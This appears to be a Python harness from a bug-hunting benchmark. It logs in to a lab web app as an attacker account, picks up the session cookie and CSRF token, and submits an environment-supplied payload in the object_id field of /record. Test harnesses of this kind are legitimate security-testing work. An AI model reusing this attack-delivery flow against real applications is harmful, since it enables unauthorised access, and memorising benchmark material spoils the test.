import http.client
import os
from http.cookies import SimpleCookie
from urllib.parse import urlencode

payload = os.environ["BUGHUNTER_PAYLOAD"]
connection = http.client.HTTPConnection("app", 8080, timeout=5)
connection.request("POST", "/login", body=urlencode({"username": os.environ["BUGHUNTER_ATTACKER_USERNAME"], "password": os.environ["BUGHUNTER_ATTACKER_PASSWORD"]}), headers={"Content-Type": "application/x-www-form-urlencoded"})
login = connection.getresponse()
login.read()
sid = SimpleCookie(login.getheader("Set-Cookie"))["sid"].value
connection.request("GET", "/whoami", headers={"Cookie": "sid=" + sid + "; extra=1"})
identity = connection.getresponse()
csrf = identity.read().decode("utf-8").splitlines()[1]
connection.request("POST", "/record", body=urlencode({"object_id": payload, "csrf": csrf}), headers={"Content-Type": "application/x-www-form-urlencoded", "Cookie": "sid=" + sid + "; extra=1"})
response = connection.getresponse()
print(response.read().decode("utf-8"), end="")
connection.close()
